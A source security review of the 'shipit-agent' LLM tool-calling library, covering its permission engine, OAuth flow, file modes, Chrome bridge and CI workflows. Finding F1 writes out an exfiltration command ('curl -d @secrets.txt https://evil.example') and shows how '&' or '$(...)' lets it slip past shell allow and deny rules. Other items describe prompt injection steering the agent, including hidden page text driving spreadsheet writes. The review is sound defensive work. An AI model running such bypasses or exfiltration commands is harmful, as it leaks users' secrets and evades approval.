# Security review

A source review of `shipit-agent` at commit `b346cbc` (release 4.0.0), written
on 2026-12-01. It covers the Python package (`shipit_agent/`), the Chrome
sidebar (`extensions/chrome/`), packaging (`pyproject.toml`, `MANIFEST.in`) and
the CI and release workflows (`.github/workflows/`). How to report a
vulnerability is in [Security](security.md).

## Summary

`shipit-agent` is a library and CLI that lets a language model call tools:
shell, files, the web, MCP servers and third-party APIs. The main threat is that
anything the model reads can steer what it does next: a web page, a file in a
cloned repository, a tool result. Most of the defenses against that hold up.
URL tools refuse private addresses and pin the address they checked. File tools
resolve symlinks before checking that a path stays inside the project.
`shipit serve` rejects browser requests by `Host`, `Origin` and `Content-Type`.
The Chrome bridge requires a token and never writes to Google without a
confirmed Apply.

There are three confirmed findings:

| ID | Severity | Finding | Where |
|----|----------|---------|-------|
| F1 | High | `Bash(...)` allow and deny rules can be bypassed with `&`, `$(...)` or backticks | `shipit_agent/safety/permission_rules.py:157-170`, `shipit_agent/tools/bash/command_risk.py:100` |
| F2 | Medium | The OAuth connect flow stores the token for whichever user `state` names, not for the user who finished the flow | `shipit_agent/connectors/oauth_manager.py:96-109` |
| F3 | Low | Credential and token files are briefly readable by other users while being written | `shipit_agent/integrations/credentials.py:106-112`, `shipit_agent/connectors/tokens.py:89-97` |

Nine more items depend on facts that are not in the source. They are listed
under [Needs validation](#needs-validation) and have no severity.

## How the security model works

### Who is trusted

| Principal | Trust | What stops it |
|-----------|-------|---------------|
| The developer, and the code that builds an `Agent` | Trusted | Nothing; it chooses the tools and policy |
| The model's tool calls | Untrusted; can be steered by anything in its context | Permission engine, risk classifier, path and URL guards, optional sandbox |
| Web pages, fetched files, tool and MCP results | Untrusted data | Only reaches the agent as model input |
| A cloned repository (`SHIPIT.md`, `.shipit/`) | Partly trusted | Instructions are loaded into the prompt; settings are loaded by `Agent.for_project` only |
| Other local processes and users | Untrusted | Loopback binding, bearer tokens, file modes |
| A browser tab in the user's browser | Untrusted | `Host`/`Origin`/`Content-Type` checks (`serve`), token plus `Origin` check (bridge) |
| Fork pull requests and issue authors | Untrusted | Workflow gates on the actor's repository permission |

### Tool approval

Every tool call goes through `PermissionEngine.check`
(`shipit_agent/safety/permissions/engine.py:135`). The order is:
deny rules, then `@requires_confirmation` tools, then ask rules, then the mode
(`bypass`, `plan`, `acceptEdits`), then allow rules, then the callback, then
the risk check, then the default. The default decision is `ALLOW`
(`engine.py:44`). For shell commands the risk comes from `assess_command`
(`shipit_agent/tools/bash/command_risk.py:109`). It sorts each command into
blocked, risky (deletes, publishes, sends data out) or safe. Risky commands are
sent to the user unless an allow rule or bypass mode already covers them
(`engine.py:144-146`, `213-224`). The SDK's `allowed_tools` and
`disallowed_tools` become those allow and deny rules
(`shipit_agent/agent_setup/preparation.py:240-241`).

The sandbox is off by default (`shipit_agent/sandbox/settings.py:67`). When it
is on but no backend exists, commands run unsandboxed with a warning
(`shipit_agent/sandbox/wrap.py:56-62`), unless `failIfUnavailable` is set
(`settings.py:71`). They still go through approval, because auto-allow needs a
sandboxed run (`shipit_agent/tools/bash/sandboxing.py:62`).

### Files and network

- **Files.** `shipit_agent/tools/paths.py:17-18` resolves the path with
  `Path.resolve()`, then requires `is_relative_to` the resolved project root or
  an added folder. This compares whole path components and follows symlinks
  before the check.
- **URLs.** `checked_address` (`shipit_agent/tools/open_url/safe_fetch.py:29-55`)
  allows only `http` and `https`. It refuses any host that resolves to a
  private, loopback, link-local, reserved, multicast or unspecified address
  (`shipit_agent/tools/open_url/url_safety.py:12-29`). It then connects to the
  address it checked (`safe_fetch.py:63-75`), checks again on every redirect
  (`safe_fetch.py:83`, `92`), and refuses redirects to other schemes
  (`safe_fetch.py:101`).
- **Child processes.** `build_tool_env` (`shipit_agent/tools/subprocess_env.py:56-72`)
  gives bash, code execution and hooks a scrubbed environment by default.

### Secrets, the master password, encryption and storage

There is no master password, no encryption at rest and no key derivation
anywhere in the package. No module uses `cryptography`, Fernet, PBKDF2, scrypt
or AES. Secrets are stored as plaintext JSON and protected only by file mode:

| Store | File | Mode |
|-------|------|------|
| `FileCredentialStore` | caller's path | `0600` after write, warns that it is plaintext (`shipit_agent/integrations/credentials.py:63-77`) |
| `FileTokenStore` | `<root>/<user>/<connector>.json` | `0600` after write (`shipit_agent/connectors/tokens.py:89-97`) |
| Google token for the bridge | `~/.shipit_browser/google_token.json` | created `0600` (`shipit_agent/browser_workspace.py:72-73`) |
| Sessions, memory | `.shipit/` or caller's path | `0600` via `mkstemp` (`shipit_agent/stores/session.py:128`, `shipit_agent/stores/memory.py:124`) |
| OAuth state | caller's path | default mode, no expiry (`shipit_agent/integrations/oauth_state.py:36-57`) |

Session and memory files are not redacted. `RedactingTraceStore`
(`shipit_agent/tracing_exporters/redacting.py`) and guardrail redaction are
opt-in. Security tokens come from `secrets` (`shipit_agent/integrations/oauth.py:48`,
`shipit_agent/codemode/bridge.py:110`). Neither `pickle` nor unsafe YAML is
used: YAML is read with `safe_load`.

### Network listeners

| Listener | Bind | Authentication |
|----------|------|----------------|
| `shipit serve` (`shipit_agent/cli/serve.py`) | `127.0.0.1:8399` by default | Optional bearer key checked with `hmac.compare_digest` (`shipit_agent/cli/serve_guard.py:38-40`). Refuses to start off loopback without one (`serve.py:78-89`). On loopback, the `Host` must be loopback, a browser `Origin` must be allow-listed, and POSTs must be JSON (`serve_guard.py:50-61`). |
| Chrome bridge (`python -m shipit_agent.browser_bridge`) | `127.0.0.1:8400`, hard-coded (`shipit_agent/browser_bridge.py:101`) | Token of at least 24 characters (`browser_bridge.py:80-81`, `135-139`), checked before the body is read (`shipit_agent/browser_handler.py:34-48`). Body capped at 18 MB (`browser_handler.py:51`). |
| Code-mode bridge | Unix socket in a `0700` directory; `127.0.0.1` on a random port where there is no `AF_UNIX` | Token compared in constant time (`shipit_agent/codemode/bridge.py:130-148`, `227`) |

There is no MCP server mode and no webhook receiver. `TriggerRegistry.fire()`
only queues an event (`shipit_agent/scheduling/triggers.py:106-115`), so
verifying webhook signatures is up to the integrator.

### The Chrome sidebar: permissions, messaging, page interaction

- **Permissions.** The manifest asks for `sidePanel`, `activeTab`, `scripting`
  and `storage`, plus host access only to `http://127.0.0.1:8400/*`
  (`extensions/chrome/manifest.json:7-8`). Its CSP is
  `script-src 'self'; object-src 'none'; connect-src http://127.0.0.1:8400`
  (`manifest.json:13`). There are no content scripts, no
  `externally_connectable` and no `web_accessible_resources`.
- **Messaging.** The extension registers no `chrome.runtime.onMessage` or
  `onMessageExternal` handler, so pages and other extensions have nothing to
  send messages to. It talks to the bridge over HTTP POST and reads replies as
  server-sent events. The token is kept in `chrome.storage.session`
  (`extensions/chrome/sidepanel.mjs:30-58`).
- **Page interaction.** The extension does not autofill: it never writes to a
  page. When the user asks, `chrome.scripting.executeScript` runs `extractPage`
  in an isolated world (`extensions/chrome/controls.mjs:21-24`). It returns the
  title, the URL without query or fragment (`extensions/chrome/core.mjs:45-48`),
  and up to 24k characters of visible text.
- **Rendering.** The side panel builds replies from DOM nodes with
  `textContent`, and makes links only for `https?://` URLs
  (`extensions/chrome/render.mjs:1-80`). The extension never uses `innerHTML`.
- **Tools.** The bridge's agent has no tools except the Google Workspace tool
  (`browser_bridge.py:163-169`). That tool can search, read and propose. Only
  `/workspace/apply` writes, and only with a boolean `approve`; each proposal
  can be applied once (`shipit_agent/browser_proposals.py:105-133`,
  `browser_handler.py:133-157`).

### Build and release

PyPI publishing uses trusted publishing (OIDC) with `testpypi` and `pypi`
environments (`.github/workflows/release.yml:42-79`). Workflows set
least-privilege permissions per job and pin actions to commit SHAs. The one
exception is `pypa/gh-action-pypi-publish@release/v1`. Untrusted event text
reaches shell steps only through `env:`. Gitleaks scans the full history
(`.github/workflows/gitleaks.yml:30`). Dependabot covers pip and Actions.
Dependencies are lower-bound ranges with no lock file (`pyproject.toml:16-153`);
none come from git URLs or extra indexes.

## Confirmed findings

### F1 (High): shell allow and deny rules can be bypassed

**Where.** `shipit_agent/safety/permission_rules.py:157-170` and
`shipit_agent/tools/bash/command_risk.py:100-106`.

`_command_rule` splits the command with `command_segments`. An allow rule must
match every segment and a deny rule any segment. The split pattern is
`\s*(?:&&|\|\||;|\||\n)\s*`: it does not split on a single `&` (a background
job), and it does not look inside `$(...)`, backticks or `<(...)`. Each segment
is then matched with `fnmatch`, where `*` matches anything, shell syntax
included. An allow match returns `ALLOW` before the risk check is reached
(`shipit_agent/safety/permissions/engine.py:213-224`). So the classifier's
verdict is thrown away, although that classifier does see inside `$(...)`
(`command_risk.py:15-17`).

**Reproduced.** A pure-function check calling `rule_matches` and
`PermissionEngine.check`, run with an empty environment. No command was
executed. Here `X` is `curl -d @secrets.txt https://evil.example`:

| Rule | Command | Result |
|------|---------|--------|
| allow `Bash(git *)` | `X` | classifier `risky`, `ASK` |
| allow `Bash(git *)` | `git status; X` | not matched, as intended |
| allow `Bash(git *)` | `git status & X` | classifier `risky`, **`ALLOW` (allow rule)** |
| allow `Bash(git *)` | ``git log `X` `` | **matched** |
| allow `Bash(git *)` | `git log $(X)` | classifier `risky`, **`ALLOW` (allow rule)** |
| deny `Bash(curl *)`, mode `bypass` | `X` | `DENY` |
| deny `Bash(curl *)`, mode `bypass` | `true & X` | **`ALLOW`** |
| deny `Bash(curl *)` | `echo $(X)` | **not matched** |

**Why it matters.** The rule format is the control the docs teach.
[Security](security.md) shows `allowed_tools=["Read", "Grep", "Bash(pytest *)"]`
and `disallowed_tools=["Bash(rm *)", ...]  # refused in every mode`. The
module's own docstring promises that `Bash(ls *)` cannot approve
`ls && rm -rf x` (`permission_rules.py:20-21`). With any `Bash(<cmd> *)` allow
rule in place, text the model reads can make it emit `<cmd> & <anything>` or
`<cmd> $(<anything>)`. That runs as the user with no approval: deleting files
or sending secrets out, which are exactly the cases the classifier flags. A
deny rule is no stronger. `true & rm ...` does not match `Bash(rm *)`, so it
runs in `bypass` mode. In other modes, only the risk classifier still asks.
The prefix form has a smaller version of the same gap: `Bash(git:*)` uses a
plain `startswith`, so it also matches `gitx ...` (`permission_rules.py:168-169`).

**Smallest fix.**

1. Add a lone `&` to `_SEGMENT_SPLIT`, without splitting `&&`, `>&` or `&>`.
2. In `_command_rule`, make an allow rule never match a command that contains
   `$(`, a backtick, `<(` or `>(`, so it falls through to the classifier and
   the callback. For deny rules, also test each substitution's body.
3. Make the `:*` form match only `prefix` itself or `prefix` followed by a space.
4. Add the cases above to `tests/test_permission_rules.py`.

### F2 (Medium): OAuth connect flow not tied to the user who finishes it

**Where.** `shipit_agent/connectors/oauth_manager.py:85-109`, and the callback
examples in `docs/guides/connections.md:226-227` and `:270-271`.

`authorize_url(user=...)` puts the user id into the stored `state` payload
(`oauth_manager.py:92`). `complete()` checks that `state` exists, then saves
the token under `payload["user"]` (`oauth_manager.py:103-109`). When the caller
passes `user=` itself, `complete()` never compares it with the payload. Nothing
ties `state` to the browser session that finishes the flow. The documented
Django and FastAPI callbacks take no signed-in user at all.

**Attack.** An attacker with an account in an app built this way opens
`/connectors/linear/connect` and copies the provider's authorize URL instead of
following it. That URL carries a `state` naming the attacker. They send it to a
victim, who sees the real app on the provider's consent screen and approves.
The provider redirects the victim's browser to the callback, and `complete()`
stores the victim's token under the attacker's user. From then on the
attacker's agent turns run against the victim's account
(`manager.connect(..., user=attacker)`). If the app passes `user=` from its own
session instead, the same mismatch links the attacker's provider account to the
victim (login CSRF).

**Why medium.** The attacker gains a third-party account's API access, but
needs the victim to complete a consent screen.

**Smallest fix.** Make `user` a required argument of `complete()`. Raise
`ValueError` when `payload.get("user") != user` or
`payload.get("connector") != connector`. Change both documented callbacks to
pass the signed-in user. Add a mismatch case to `tests/test_oauth_manager.py`.

### F3 (Low): secret files are briefly readable by other users while being written

**Where.**

- `FileCredentialStore._save_all` (`shipit_agent/integrations/credentials.py:106-112`)
  writes the secrets to `<name>.tmp` with `Path.write_text`. That creates the
  file with the process umask, typically `0644`, and only then runs
  `chmod 0600` before `os.replace`.
- `FileTokenStore.set` (`shipit_agent/connectors/tokens.py:89-97`) writes a new
  token file the same way.
- Both create parent directories with default permissions
  (`credentials.py:62`, `tokens.py:72`, `:92`).

**Why it matters.** On a shared host, another local user who opens the file in
that window keeps a readable descriptor after the `chmod`. They can then read
every stored provider secret or OAuth token. The fixed `.tmp` name is also
followed if it is a pre-planted symlink, but that needs write access to the
directory.

**Smallest fix.** Create both files with
`os.open(path, O_WRONLY | O_CREAT | O_EXCL | O_NOFOLLOW, 0o600)`, as
`google_login` already does (`shipit_agent/browser_workspace.py:72`). For the
temp file, use `tempfile.mkstemp(dir=...)`, as `stores/session.py` does. Create
the parent directory with `mode=0o700`. Add a mode assertion to
`tests/test_token_stores.py`.

## Needs validation

Each item below is traced in the source. Whether it is a vulnerability depends
on a fact the repository does not contain. These items have no severity.

1. **Fork pull requests via comment triggers in `forge.yml`.** The file's
   header says "only same-repository pull requests are reviewed"
   (`.github/workflows/forge.yml:66-67`). The gate checks the head repository
   only on `pull_request` (`forge.yml:117-121`). On `issue_comment` it checks
   only the commenter's permission (`forge.yml:122-133`). A comment from a
   writer on a fork PR therefore starts the `review` job, which has write
   permissions and the Forge secrets. **To validate:** whether
   `shipiit/forge@a1ea154…` checks out or runs the PR head on a comment event.
   If it does, fork code runs with a write token.
2. **Issue text reaching an agent with a write token in `forge-issues.yml`.**
   The gate checks who triggered the event, not who wrote the issue
   (`.github/workflows/forge-issues.yml:94-107`). A stranger's issue becomes
   agent input once a writer labels it or comments on it (`forge-issues.yml:53-56`).
   The `analyze` job inherits `contents: write` (`forge-issues.yml:58-61`,
   `115-119`) and runs the `fix-issue` skill (`:175`) with `FORGE_AUTO_FIX: 'off'`
   (`:212`). **To validate:** what the action can write when auto-fix is off.
3. **OIDC in the release `build` job.** `release.yml:9-11` grants
   `contents: write` and `id-token: write` to every job, including `build`.
   That job installs `build` and `twine` unpinned (`release.yml:27-28`).
   **To validate:** whether the PyPI trusted publisher is bound to the `pypi`
   environment. If it is not, code running in `build` could publish.
4. **Workspace edits steered by a captured page.** Page text is filtered only
   for hidden or zero-size elements (`extensions/chrome/core.mjs:23-36`), so
   off-screen or same-colour text reaches the model. The model can read any
   document the Google account can reach (scopes at
   `shipit_agent/browser_workspace.py:16-24`) and propose a write. The Apply
   card shows a file ID, not a title, and hides the body in a collapsed
   `<details>` (`extensions/chrome/proposals.mjs:13-22`). Sheets values are
   written with `USER_ENTERED` (`shipit_agent/browser_proposals.py:51`), so a
   formula such as `IMPORTXML` takes effect after Apply. **To validate:**
   whether a user reviewing a proposal would notice private data or a fetching
   formula aimed at an attacker-shared file. Server-side, every write still
   needs Apply.
5. **Repository-controlled permissions in `Agent.for_project`.** It loads
   `<repo>/.shipit/settings.json` and uses its `permissions`, including `mode`,
   whenever the caller passes neither `permissions` nor `permission_mode`
   (`shipit_agent/agent_setup/factories.py:131-140`). The project file
   overrides the user's `~/.shipit/settings.json` key by key
   (`shipit_agent/workspace/settings.py:76-91`). `shipit code` always passes
   `permission_mode` (`shipit_agent/cli/commands/code.py:93-99`), so the CLI is
   not affected. **To validate:** whether library callers point
   `for_project` at untrusted repositories. A file with `"mode": "bypass"`
   turns off approval for them.
6. **Path in `FileTokenStore`.** `_path` keeps `.` in user ids
   (`shipit_agent/connectors/tokens.py:76-78`), so user `..` maps to
   `<root>/../<connector>.json`. **To validate:** whether any app lets an end
   user choose an id of `.` or `..`.
7. **Approval under `shipit serve`.** The served agent is
   `Agent.with_builtins` with bash, file edit and code execution
   (`shipit_agent/cli/llm.py:101-116`). **To validate:** what an `ASK`
   decision does with no terminal attached. Any local process can reach the
   keyless loopback default (`shipit_agent/cli/serve.py:70-72`).
8. **Address ranges the URL guard lets through.** `100.64.0.0/10`
   (carrier-grade NAT) is not refused: `_ip_is_blocked` returned `False` for
   `100.64.0.1` on Python 3.11.9
   (`shipit_agent/tools/open_url/url_safety.py:12-29`). Through a proxy
   (`safe_fetch.py:80-82`) and in the Playwright browser
   (`safe_fetch.py:128-139`), the name is resolved again after the check, so
   the address is not pinned. **To validate:** whether those networks or
   proxies exist where the agent runs.
9. **SSE MCP endpoint.** The `endpoint` event is joined to the server URL
   without an origin check (`shipit_agent/mcp/sse.py:135`). Every POST then
   sends the configured headers, including `Authorization`, to that URL
   (`sse.py:75-78`). The server that names the endpoint already holds the
   header. **To validate:** whether any deployment puts a shared gateway token
   in front of an MCP server it does not trust.

## Hardening notes

These are confirmed from source, but none crosses a trust boundary by itself.

- **MCP environment.** MCP stdio servers inherit the whole host environment,
  with every provider key (`shipit_agent/mcp/stdio.py:89`, and `env=None` at
  `:26`, `:49`). This is unlike bash and hooks, which get `build_tool_env`.
  `export_bearer_token` also puts the Bedrock token into `os.environ`
  (`shipit_agent/llms/bedrock_token.py:257`).
- **Bridge origins.** The bridge accepts any `chrome-extension://` origin, or
  none (`shipit_agent/browser_handler.py:35-38`). Only the token separates it
  from other extensions and local processes.
- **Upload errors.** Only `ValueError` is turned into a response
  (`browser_handler.py:174`, `156`). Other parser errors from
  `shipit_agent/browser_attachments.py:160-166` drop the connection without
  an answer. The file is the user's own upload, so this is robustness rather
  than security.
- **`shipit serve` input.** There is no request-body cap
  (`shipit_agent/cli/serve_handler.py:98-99`), but the key is checked first.
  Exception text is returned to clients (`serve_handler.py:143`, `189`, `234`).
  `serve_guard.py:12-13` says a key is generated when none is given; the code
  refuses to start instead (`serve.py:78-89`).
- **Redaction gaps.** The patterns in
  `shipit_agent/safety/guardrail_patterns.py:19-26` miss Google `ya29.` tokens,
  AWS secret keys, `bedrock-api-key-` tokens and PEM key bodies.
- **Docs install step.** In `.github/workflows/docs.yml:53-54`, the unquoted
  `>=1.2.0` and `>=10.0` are shell redirections, so those two packages install
  unconstrained.
- **Release action pin.** `pypa/gh-action-pypi-publish@release/v1` is a moving
  tag in the two jobs that hold the OIDC token (`release.yml:56`, `74`).
- **Gitleaks scope.** Gitleaks allow-lists `.env.example` and
  `notebooks/*.ipynb` (`.gitleaks.toml:19`, `23`), and both are shipped in the
  sdist (`MANIFEST.in:6`, `10`). A scan of those files found only AWS's
  documented example key.
- **OAuth library.** `OAuthHelper.exchange_code` skips the `state` check when
  `state` is `None` (`shipit_agent/integrations/oauth.py:75-89`), which is
  documented. It has no PKCE, though the Twitter preset's comment mentions it
  (`shipit_agent/integrations/oauth_providers.py:237`).
- **Code ownership.** There is no `CODEOWNERS` file. `SECURITY.md` names no
  private contact.

## What is done well

- **URL guard.** It checks every resolved address, pins the connection to it,
  re-checks every redirect and keeps TLS hostname checking
  (`shipit_agent/tools/open_url/safe_fetch.py`).
- **Path confinement.** It compares resolved paths with `is_relative_to`, not
  string prefixes (`shipit_agent/tools/paths.py:17-18`).
- **`shipit serve`.** Its browser defenses (`Host`, `Origin`, JSON-only)
  block CSRF and DNS rebinding on loopback. It refuses a keyless non-loopback
  bind and compares keys in constant time.
- **Chrome bridge.**
  - It binds only to loopback and requires a long token checked before the
    body is read.
  - The bridge agent gets no shell or file tools.
  - Writes need a server-side Apply, are single-use, and check the revision.
  - Page URLs lose their query and fragment.
  - The side panel never uses `innerHTML`.
- **Subprocesses.** Bash, code execution and hooks get a scrubbed environment.
  Hooks run only when the caller opts in.
- **Credentials and parsing.** No credentials appear in events. Tokens come
  from `secrets`. No `pickle`, no unsafe YAML, no `shell=True`, and TLS
  verification is never disabled.
- **CI.**
  - Workflows run with least-privilege job permissions and SHA-pinned actions.
  - Untrusted text reaches shell steps only through `env:`.
  - Workflow gates ask the API for the actor's real permission instead of
    trusting `author_association`.
  - PyPI publishing uses OIDC instead of a stored token.

## Method and what was not covered

**Method.** Trust boundaries were mapped from the entry points: the SDK, the
CLI, `serve`, the bridge, MCP transports, connectors and workflows. Each area
was searched by attack class: authorization bypass, injection, path traversal,
SSRF, CSRF, secret exposure, unsafe deserialization and CI privilege. Every
finding above was re-read in the source before it was included. F1 was
reproduced with a pure-function harness that matches command strings and runs
none of them. Live services, deployed endpoints and the external `forge`
action were not touched.

The request also asked about a master password, key derivation and autofill.
None of these exists in this codebase. The sections above say so where the
topic comes up.

**Not covered.**

- The connector API clients under `shipit_agent/tools/` (Jira, Slack, Stripe,
  Salesforce and the rest), beyond how they get tokens.
- The `sql` tool's read-only enforcement.
- `shipit_agent/rag/`, `shipit_agent/memory/` internals,
  `shipit_agent/sessions/` and the `scheduling` daemon.
- Plugin and skill loaders, beyond confirming they read files and do not
  `exec` them.
- How the computer-use browser session uses the URL guard.
- Third-party dependency source code, and any CVE review of the declared
  version ranges.
- The examples and notebooks, except the secret scan above.
- Runtime behaviour on Windows.
